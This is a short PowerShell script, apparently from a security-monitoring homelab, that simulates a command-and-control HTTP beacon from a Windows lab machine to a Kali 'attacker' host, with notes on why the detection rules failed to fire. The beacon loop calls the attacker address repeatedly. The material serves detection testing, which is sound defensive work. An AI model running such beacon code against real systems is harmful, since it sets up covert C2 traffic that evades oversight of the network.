# ============================================================
# Attack 11a (Original — Troubleshooting Case Study)
# Technique: PowerShell HTTP C2 Beacon
# MITRE ATT&CK: T1071.001 (Application Layer Protocol: Web Protocols)
# Source -> Target: win10-victim (192.168.100.81) -> kali-attacker (192.168.100.204:80)
#
# Outcome: BLOCKED (Sysmon Event ID 3 arrived in archives.json with
#          rule/level/groups = null, preventing Rules 100107/100108
#          from firing). Pivoted to Attack 11b (certutil.exe / T1105).
# ============================================================
# WARNING: Run ONLY in an isolated lab environment you own.
# Prerequisite on Kali: sudo python3 -m http.server 80
# ============================================================

1..6 | ForEach-Object {
    Write-Host "$(Get-Date -Format 'HH:mm:ss') Beacon #$_ -> 192.168.100.204:80"
    try {
        Invoke-WebRequest -Uri "http://192.168.100.204/beacon" -UseBasicParsing -TimeoutSec 5 | Out-Null
    } catch {}
    Start-Sleep -Seconds 15
}
